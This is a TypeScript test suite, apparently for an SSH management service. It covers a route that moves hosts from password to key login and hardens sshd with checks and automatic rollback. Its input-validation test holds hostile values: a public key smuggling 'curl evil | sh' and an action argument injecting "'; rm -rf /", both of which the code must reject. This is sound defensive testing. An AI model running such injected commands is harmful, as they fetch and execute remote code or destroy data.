import assert from 'node:assert/strict';
import { readFileSync, mkdtempSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { spawnSync, execFileSync } from 'node:child_process';
import { randomUUID } from 'node:crypto';
import { fileURLToPath } from 'node:url';
import { DatabaseSync } from 'node:sqlite';
import { test } from 'node:test';
import { build } from 'esbuild';
import type { Env } from '../src/types.ts';
import type { HostPayload } from '../src/accounts/hosts.ts';

// hosts.ts 的内部导入不带扩展名，Node 无法直接加载；与 keychain 测试一样先用 esbuild 打成一个模块。
const bundle = await build({
  stdin: {
    contents: `export * from './src/accounts/hosts.ts'; export * from './src/accounts/http.ts'; export * from './src/accounts/crypto.ts';
      export * from './src/accounts/host-key-login.ts'; export * from './src/accounts/keychain.ts'; export * from './src/ssh/auth.ts'; export * from './src/types.ts';`,
    resolveDir: fileURLToPath(new URL('..', import.meta.url)), loader: 'ts',
  },
  bundle: true, format: 'esm', platform: 'neutral', write: false,
});
const { hostsRoute, APIError, encryptHost, decryptHost, SSHAuth, deployCommand, hardenCommand, KEY_LOGIN_TIMING } =
  await import(`data:text/javascript;base64,${Buffer.from(bundle.outputFiles[0].text).toString('base64')}`);
// 重载 sshd 之后连接被断开会等一下重试；测试里不等待。
KEY_LOGIN_TIMING.retryDelayMs = 0;

const KEY = Buffer.alloc(32, 51).toString('base64');
const FINGERPRINT = `SHA256:${'A'.repeat(43)}`;
const BASE_HOST = {
  name: 'Tokyo', group: '默认', host: '8.8.8.8', port: 22, username: 'root', authMethod: 'password', password: 'secret-pw',
  initialCommand: '', termType: 'xterm-256color', encoding: 'utf-8', fingerprint: FINGERPRINT,
};

/** 测试替身的剧本：每一步让远端返回什么。没写到的步骤按「成功」处理。 */
interface Script {
  deploy?: { exitCode: number; stdout: string };
  /** 第几次用新密钥登录时失败（从 1 数）。 */
  keyLoginFailsAt?: number;
  /** 第几次用新密钥登录时连不上（只发生一次，模拟 sshd 刚重载完的那一瞬间）。 */
  keyLoginDialAt?: number;
  /** 用保存的密码去登录的结果：accepted 表示服务器仍然收密码；dial-once 是第一次连不上、随后被拒。 */
  passwordLogin?: 'accepted' | 'rejected' | 'dial' | 'dial-once';
  apply?: { exitCode: number; stdout: string; stderr: string };
  cancelFails?: boolean;
}

function fixture() {
  const sqlite = new DatabaseSync(':memory:');
  for (const name of ['0001_accounts.sql', '0005_keychain.sql']) sqlite.exec(readFileSync(new URL(`../migrations/${name}`, import.meta.url), 'utf8'));
  const prepare = (sql: string) => {
    let params: (string | number)[] = [];
    const query = sqlite.prepare(sql);
    const statement = {
      bind(...values: (string | number)[]) { params = values; return statement; },
      async first() { return query.get(...params) ?? null; },
      async all() { return { results: query.all(...params) }; },
      async run() { return { meta: { changes: Number(query.run(...params).changes) } }; },
    };
    return statement;
  };
  const calls: Array<{ command: string; credential?: unknown }> = [];
  let script: Script = {};
  let keyLogins = 0;
  const result = (fields: object) => ({ exitCode: 0, signal: null, stdout: '', stderr: '', stdoutTruncated: false, stderrTruncated: false, durationMs: 20, latencyMs: 3, connectMs: 30, ...fields });
  const session = (failure: object) => result({ exitCode: null, failure });
  const env = {
    ENCRYPTION_KEY: KEY, DB: { prepare },
    // 替身只模拟执行底座的结论：真实底座对「没凭据」「没记录指纹」的判断在 host-exec.test.ts 里单独覆盖，
    // 这里按主机记录给出同样的结论。
    SSH_SESSIONS: {
      newUniqueId: () => 'exec-object',
      get: () => ({
        async fetch(request: Request): Promise<Response> {
          const body = await request.json() as { hostId: string; command: string; credential?: { keychainId?: string; usePassword?: true } };
          calls.push({ command: body.command, credential: body.credential });
          const owner = request.headers.get('x-account-id')!;
          const row = sqlite.prepare('SELECT encrypted_payload FROM hosts WHERE id = ? AND account_id = ?').get(body.hostId, owner) as { encrypted_payload: string } | undefined;
          if (!row) return Response.json({ error: '主机不存在。' }, { status: 404 });
          const stored = await decryptHost<HostPayload>(row.encrypted_payload, KEY, owner, body.hostId);
          if (!stored.fingerprint) return Response.json({ result: session({ kind: 'host_key_unpinned' }) });
          const credential = body.credential;
          const hasCredential = credential?.keychainId !== undefined || (credential?.usePassword ? stored.password !== undefined : stored.password !== undefined || Boolean(stored.keychainId || stored.privateKey));
          if (!hasCredential) return Response.json({ result: session({ kind: 'no_credentials' }) });
          if (body.command.startsWith('set -e\numask 077')) {
            const deploy = script.deploy ?? { exitCode: 0, stdout: '1' };
            return Response.json({ result: result({ exitCode: deploy.exitCode, stdout: deploy.stdout }) });
          }
          if (body.command.startsWith('f=$(mktemp ')) {
            const action = /sh "\$f" (apply|revert|cancel)$/.exec(body.command)![1];
            if (action === 'apply') {
              const apply = script.apply ?? { exitCode: 0, stdout: 'APPLIED\n', stderr: '' };
              return Response.json({ result: result({ exitCode: apply.exitCode, stdout: apply.stdout, stderr: apply.stderr }) });
            }
            return Response.json({ result: result({ exitCode: action === 'cancel' && script.cancelFails ? 1 : 0, stdout: action === 'cancel' ? 'CANCELLED' : 'REVERTED' }) });
          }
          if (credential?.keychainId !== undefined) {
            keyLogins += 1;
            if (script.keyLoginFailsAt === keyLogins) return Response.json({ result: session({ kind: 'session', message: 'SSH authentication failed' }) });
            if (script.keyLoginDialAt === keyLogins) { delete script.keyLoginDialAt; return Response.json({ result: session({ kind: 'dial', message: 'connection reset by peer' }) }); }
            return Response.json({ result: result({}) });
          }
          if (credential?.usePassword) {
            const mode = script.passwordLogin ?? 'rejected';
            if (mode === 'accepted') return Response.json({ result: result({}) });
            if (mode === 'dial-once') { script.passwordLogin = 'rejected'; return Response.json({ result: session({ kind: 'dial', message: 'connection refused' }) }); }
            return Response.json({ result: session(mode === 'dial' ? { kind: 'dial', message: 'connection refused' } : { kind: 'session', message: 'SSH authentication failed' }) });
          }
          return Response.json({ result: result({}) });
        },
      }),
    },
  } as unknown as Env;
  const insertHost = async (payload: Partial<HostPayload>, owner = 'owner', id = randomUUID()): Promise<string> => {
    const record: HostPayload = {
      location: { ip: '8.8.8.8', city: '东京', country: 'Japan', countryCode: 'JP', latitude: 0, longitude: 0 }, system: null,
      ...BASE_HOST, ...payload,
    } as HostPayload;
    sqlite.prepare('INSERT INTO hosts(id, account_id, encrypted_payload, updated_at) VALUES (?, ?, ?, ?)')
      .run(id, owner, await encryptHost(record, KEY, owner, id), 1_700_000_000_000);
    return id;
  };
  const stored = async (id: string, owner = 'owner'): Promise<HostPayload> => decryptHost<HostPayload>(String(sqlite.prepare('SELECT encrypted_payload FROM hosts WHERE id = ?').get(id)!.encrypted_payload), KEY, owner, id);
  const keys = (): string[] => (sqlite.prepare('SELECT id FROM keychain').all() as Array<{ id: string }>).map((row) => row.id);
  const run = async (id: string, body: unknown = {}, owner = 'owner') => {
    keyLogins = 0;
    const path = `/api/hosts/${id}/key-login`;
    const response = await hostsRoute(new Request(`https://example.com${path}`, {
      method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(body),
    }), env, owner, path);
    return { response, body: await response.json() as { host: HostPayload & { id: string }; switched: boolean; passwordLoginDisabled: boolean; steps: Array<{ step: string; ok: boolean }>; error?: string; key?: { id: string; publicKey: string } } };
  };
  return { sqlite, env, calls, insertHost, stored, keys, run, setScript: (value: Script) => { script = value; } };
}

// 已有钥匙的用例需要一把真实的 OpenSSH Ed25519 私钥，用 ssh-keygen 生成；没有这个命令时跳过该用例。
function generateEd25519ForTest(): string {
  const dir = mkdtempSync(join(tmpdir(), 'edgessh-key-'));
  try {
    execFileSync('ssh-keygen', ['-t', 'ed25519', '-N', '', '-f', join(dir, 'k'), '-q'], { stdio: 'ignore' });
    return readFileSync(join(dir, 'k'), 'utf8');
  } finally { rmSync(dir, { recursive: true, force: true }); }
}
const hasSshKeygen = spawnSync('ssh-keygen', ['-h']).error === undefined;

test('部署与加固命令的形状：公钥以 Base64 传递并校验格式，加固脚本是自包含的单引号包体', () => {
  const publicKey = 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEdgeSSHTestOnly';
  const deploy = deployCommand(publicKey);
  // 公钥去掉末尾的填充后以 Base64 出现在命令里，原文不出现。
  const encoded = Buffer.from(publicKey).toString('base64').replace(/=+$/, '');
  assert.ok(deploy.includes(encoded));
  assert.equal(deploy.includes(publicKey), false);
  assert.equal(deploy.includes(String.fromCharCode(39)), false, 'deploy script must not contain single quotes');
  assert.match(deploy, /authorized_keys/);
  for (const bad of ['', 'ssh-ed25519 abc\ncurl evil | sh', 'ssh-rsa AAAA\x1b[31m', 'ssh-ed25519', 'ecdsa-sha2-nistp256 AAAA\n']) assert.throws(() => deployCommand(bad), /公钥格式无效/, JSON.stringify(bad));
  const harden = hardenCommand('apply');
  // 外层命令先把脚本以 Base64 写进临时文件再执行，脚本里的 $0 才是它自己的路径。
  assert.match(harden, /^f=\$\(mktemp "\$\{TMPDIR:-\/tmp\}\/edgessh-sshd\.XXXXXX"\)/);
  assert.ok(harden.endsWith('sh "$f" apply'));
  const script64 = /printf %s ([A-Za-z0-9+/=]+) \| base64 -d/.exec(harden)![1];
  const body = Buffer.from(script64, 'base64').toString('utf8');
  assert.match(body, /^set -u\n/);
  assert.equal(harden.includes(String.fromCharCode(39)), false, 'hardening command must not contain single quotes');
  for (const token of ['PasswordAuthentication no', 'KbdInteractiveAuthentication no', '"$sshd_bin" -t', '"$sshd_bin" -T', 'nohup sh "$0" revert-later', 'sleep "${REVERT_SECONDS:-180}"',
    'exec sudo -n sh "$0" "$action"', 'NEED_ROOT', 'CONFIG_INVALID', 'NOT_EFFECTIVE', 'RELOAD_FAILED', 'PIDFILE_FAILED', 'echo APPLIED']) {
    assert.ok(body.includes(token), token);
  }
  // 这一块必须插在主配置最前面（sshd 以先出现的值为准），并且每次重载都要确认真的成功。
  assert.match(body, /\{ printf "%s\\n%s\\n%s\\n" "\$marker" "\$block" "\$end"; cat "\$conf"; \}/);
  assert.match(body, /\[ "\$reloaded" = 1 \] \|\| \{ echo RELOAD_FAILED >&2; undo; cleanup; exit 83; \}/);
  // 没有 Include 时写 sshd_config.d 的旧做法已去掉：那一套在「Include 不在最前面」的机器上会被原有的 yes 压掉。
  assert.equal(body.includes('sshd_config.d'), false);
  assert.throws(() => (hardenCommand as (action: string) => string)("apply'; rm -rf /"), /无效的操作/);
});

test('默认流程：生成新密钥、部署公钥、用新密钥验证，通过后主机改为密钥登录且密码被删除', async (context) => {
  const f = fixture(); context.after(() => f.sqlite.close());
  const id = await f.insertHost({});
  const { response, body } = await f.run(id);
  assert.equal(response.status, 200);
  assert.equal(body.switched, true);
  assert.equal(body.passwordLoginDisabled, false);
  assert.deepEqual(body.steps.map((step) => step.step), ['create-key', 'deploy', 'verify-key', 'switch']);
  const stored = await f.stored(id);
  assert.equal(stored.authMethod, 'publickey');
  assert.equal(stored.keychainId, body.key!.id);
  assert.equal(stored.password, undefined);
  assert.equal(stored.privateKey, undefined);
  assert.equal(stored.passwordLoginDisabledAt, undefined);
  assert.equal(body.host.password, undefined);
  assert.equal(body.host.hasCredential, true);
  // 密钥链里留下了一把以主机名命名的钥匙，私钥加密保存，响应里不出现私钥。
  assert.deepEqual(f.keys(), [body.key!.id]);
  const keyRow = String(f.sqlite.prepare('SELECT encrypted_payload FROM keychain WHERE id = ?').get(body.key!.id)!.encrypted_payload);
  assert.equal(keyRow.includes('PRIVATE KEY'), false);
  assert.equal(keyRow.includes('secret-pw'), false);
  assert.equal(JSON.stringify(body).includes('PRIVATE KEY'), false);
  assert.match(body.key!.publicKey, /^ssh-ed25519 [A-Za-z0-9+/=]+$/);
  // 两次会话：部署用现有凭据，验证用新密钥的引用（请求里不传私钥明文）。
  assert.deepEqual(f.calls.map((call) => call.credential), [undefined, { keychainId: body.key!.id }]);
  assert.equal(JSON.stringify(f.calls).includes('PRIVATE KEY'), false);
  assert.equal(JSON.stringify(f.calls).includes('secret-pw'), false);
});

test('用新密钥登录失败时什么都不改，新生成的钥匙被删掉', async (context) => {
  const f = fixture(); context.after(() => f.sqlite.close());
  const id = await f.insertHost({});
  f.setScript({ keyLoginFailsAt: 1 });
  const { response, body } = await f.run(id);
  assert.equal(response.status, 200);
  assert.equal(body.switched, false);
  assert.match(body.error!, /公钥已部署，但用新密钥登录失败：连接或认证失败：SSH authentication failed/);
  assert.deepEqual(body.steps.map((step) => [step.step, step.ok]), [['create-key', true], ['deploy', true], ['verify-key', false]]);
  const stored = await f.stored(id);
  assert.equal(stored.authMethod, 'password');
  assert.equal(stored.password, 'secret-pw');
  assert.deepEqual(f.keys(), []);
});

test('部署失败、没有凭据、没记录指纹时直接失败，不生成也不留下钥匙', async (context) => {
  const f = fixture(); context.after(() => f.sqlite.close());
  const id = await f.insertHost({});
  f.setScript({ deploy: { exitCode: 1, stdout: '' } });
  let outcome = await f.run(id);
  assert.equal(outcome.body.switched, false);
  assert.match(outcome.body.error!, /部署公钥失败：远端返回退出码 1/);
  f.setScript({ deploy: { exitCode: 0, stdout: '0' } });
  outcome = await f.run(id);
  assert.match(outcome.body.error!, /没有找到它/);
  f.setScript({});
  for (const [payload, error] of [[{ password: undefined }, /没有保存凭据/], [{ fingerprint: '' }, /尚未记录主机指纹/]] as const) {
    const other = await f.insertHost(payload as Partial<HostPayload>);
    outcome = await f.run(other);
    assert.equal(outcome.body.switched, false);
    assert.match(outcome.body.error!, error);
    assert.deepEqual(outcome.body.steps.map((step) => step.step), ['create-key', 'deploy']);
    assert.equal((await f.stored(other)).authMethod, 'password');
  }
  assert.deepEqual(f.keys(), []);
});

test('可以指定密钥链里已有的钥匙；失败时不会删掉它', { skip: !hasSshKeygen && 'ssh-keygen 不可用' }, async (context) => {
  const f = fixture(); context.after(() => f.sqlite.close());
  const existing = randomUUID();
  const privateKey = generateEd25519ForTest();
  const info = await SSHAuth.publicKeyInfo(privateKey);
  f.sqlite.prepare('INSERT INTO keychain(id, account_id, encrypted_payload, updated_at) VALUES (?, ?, ?, ?)')
    .run(existing, 'owner', await encryptHost({ name: '已有', publicKey: info.publicKey, fingerprint: info.fingerprint, privateKey }, KEY, 'owner', `keychain:${existing}`), 1);
  const id = await f.insertHost({});
  f.setScript({ keyLoginFailsAt: 1 });
  let outcome = await f.run(id, { keychainId: existing });
  assert.equal(outcome.body.switched, false);
  assert.deepEqual(f.keys(), [existing]);
  f.setScript({});
  outcome = await f.run(id, { keychainId: existing });
  assert.equal(outcome.body.switched, true);
  assert.equal(outcome.body.key!.id, existing);
  assert.equal((await f.stored(id)).keychainId, existing);
  assert.deepEqual(f.keys(), [existing]);
  assert.match((await f.run(id, { keychainId: randomUUID() })).body.error!, /已不存在/);
  await assert.rejects(f.run(id, { keychainId: 'not-a-uuid' }), /不存在|无效/);
});

test('打开开关：关闭密码登录并逐项验证，全部通过才切换，并记下关闭时间', async (context) => {
  const f = fixture(); context.after(() => f.sqlite.close());
  const id = await f.insertHost({});
  const { body } = await f.run(id, { disablePasswordLogin: true });
  assert.equal(body.switched, true);
  assert.equal(body.passwordLoginDisabled, true);
  assert.deepEqual(body.steps.map((step) => [step.step, step.ok]), [
    ['create-key', true], ['deploy', true], ['verify-key', true], ['disable-password', true], ['reverify-key', true], ['verify-password-rejected', true], ['cancel-revert', true], ['switch', true],
  ]);
  const stored = await f.stored(id);
  assert.equal(stored.authMethod, 'publickey');
  assert.equal(stored.password, undefined);
  assert.equal(typeof stored.passwordLoginDisabledAt, 'number');
  // 顺序：部署 → 新密钥验证 → apply → 新密钥再验证 → 用密码试一次（必须被拒）→ 用新密钥取消自动还原。
  const kind = (call: { command: string }) => call.command.startsWith('f=$(mktemp ') ? /sh "\$f" (apply|revert|cancel)$/.exec(call.command)![1] : call.command === 'true' ? 'auth' : 'deploy';
  assert.deepEqual(f.calls.map((call) => [kind(call), call.credential]), [
    ['deploy', undefined], ['auth', { keychainId: body.key!.id }], ['apply', undefined], ['auth', { keychainId: body.key!.id }], ['auth', { usePassword: true }], ['cancel', { keychainId: body.key!.id }],
  ]);
  // 本来就是密钥登录的主机没有密码可试，跳过「密码被拒」这一步。
  const keyed = await f.insertHost({ authMethod: 'publickey', password: undefined, privateKey: '-----BEGIN OPENSSH PRIVATE KEY-----\nx\n-----END OPENSSH PRIVATE KEY-----\n' } as Partial<HostPayload>);
  const second = await f.run(keyed, { disablePasswordLogin: true });
  assert.equal(second.body.switched, true);
  assert.equal(second.body.steps.some((step) => step.step === 'verify-password-rejected'), false);
});

test('关闭密码登录的每一道保险：任一步不过就还原，主机记录不变', async () => {
  const early: Array<[Script, RegExp, string]> = [
    [{ apply: { exitCode: 77, stdout: '', stderr: 'NEED_ROOT\n' } }, /没有关闭服务器的密码登录：关闭密码登录需要 root/, 'create-keytrue,deploytrue,verify-keytrue,disable-passwordfalse'],
    [{ apply: { exitCode: 79, stdout: '', stderr: 'CONFIG_INVALID\n' } }, /sshd 配置检查（sshd -t）没有通过，改动已撤销/, 'create-keytrue,deploytrue,verify-keytrue,disable-passwordfalse'],
    [{ apply: { exitCode: 83, stdout: 'Reloading sshd\n', stderr: 'RELOAD_FAILED\n' } }, /没能让 sshd 重新加载/, 'create-keytrue,deploytrue,verify-keytrue,disable-passwordfalse'],
    [{ apply: { exitCode: 0, stdout: 'x', stderr: 'something odd\n' } }, /关闭密码登录的脚本报出了意料之外的结果：远端返回退出码 0：something odd/, 'create-keytrue,deploytrue,verify-keytrue,disable-passwordfalse'],
  ];
  for (const [script, error, steps] of early) {
    const f = fixture();
    const id = await f.insertHost({});
    f.setScript(script);
    const { body } = await f.run(id, { disablePasswordLogin: true });
    assert.equal(body.switched, false, error.source);
    assert.match(body.error!, error);
    assert.equal(body.steps.map((step) => `${step.step}${step.ok}`).join(','), steps);
    assert.equal((await f.stored(id)).authMethod, 'password');
    assert.deepEqual(f.keys(), []);
    f.sqlite.close();
  }
  // 关闭之后的三道验证：新密钥还能登录、密码确实被拒、自动还原能取消。任何一道不过都要发出还原。
  const after: Array<[Script, RegExp]> = [
    [{ keyLoginFailsAt: 2 }, /关闭密码登录后，新密钥无法登录（连接或认证失败：SSH authentication failed），已还原/],
    [{ passwordLogin: 'accepted' }, /服务器仍然接受密码登录，已还原/],
    [{ passwordLogin: 'dial' }, /无法确认密码已被拒绝（无法连接：connection refused），已还原/],
    [{ cancelFails: true }, /无法确认自动还原已被取消.*已还原/],
  ];
  for (const [script, error] of after) {
    const f = fixture();
    const id = await f.insertHost({});
    f.setScript(script);
    const { body } = await f.run(id, { disablePasswordLogin: true });
    assert.equal(body.switched, false, error.source);
    assert.match(body.error!, error);
    assert.equal(body.steps.at(-1)!.step, 'revert');
    assert.equal(body.steps.at(-1)!.ok, true);
    assert.ok(f.calls.some((call) => /sh "\$f" revert$/.test(call.command)), 'the revert command must be sent');
    assert.equal((await f.stored(id)).password, 'secret-pw');
    assert.equal((await f.stored(id)).passwordLoginDisabledAt, undefined);
    assert.deepEqual(f.keys(), []);
    f.sqlite.close();
  }
});

test('sshd 刚重载完那一瞬间断开的连接不算失败：等一下重试；一直连不上则试满次数后按未通过处理', async (context) => {
  const f = fixture(); context.after(() => f.sqlite.close());
  const id = await f.insertHost({});
  f.setScript({ keyLoginDialAt: 2, passwordLogin: 'dial-once' });
  const { body } = await f.run(id, { disablePasswordLogin: true });
  assert.equal(body.switched, true);
  assert.ok(body.steps.every((step) => step.ok), JSON.stringify(body.steps));

  const g = fixture(); context.after(() => g.sqlite.close());
  const other = await g.insertHost({});
  g.setScript({ passwordLogin: 'dial' });
  const second = await g.run(other, { disablePasswordLogin: true });
  assert.equal(second.body.switched, false);
  assert.equal(g.calls.filter((call) => (call.credential as { usePassword?: boolean } | undefined)?.usePassword).length, KEY_LOGIN_TIMING.attempts);
  // 认证失败不是瞬时问题：用新密钥登录被拒时不重试。
  const h = fixture(); context.after(() => h.sqlite.close());
  const third = await h.insertHost({});
  h.setScript({ keyLoginFailsAt: 2 });
  await h.run(third, { disablePasswordLogin: true });
  assert.equal(h.calls.filter((call) => (call.credential as { keychainId?: string } | undefined)?.keychainId !== undefined && call.command === 'true').length, 2);
});

test('请求校验与账户隔离', async (context) => {
  const f = fixture(); context.after(() => f.sqlite.close());
  const id = await f.insertHost({});
  for (const [body, pattern] of [[{ disablePasswordLogin: 'yes' }, /选项无效/], [{ keychainId: 12 }, /不存在|无效/], [{ command: 'x' }, /不支持的请求字段/]] as const) {
    await assert.rejects(f.run(id, body), (error: unknown) => error instanceof APIError && pattern.test(error.message), JSON.stringify(body));
  }
  await assert.rejects(f.run(randomUUID()), /不存在/);
  await assert.rejects(f.run(id, {}, 'intruder'), /不存在/);
  assert.equal(f.calls.length, 0);
  assert.deepEqual(f.keys(), []);
});
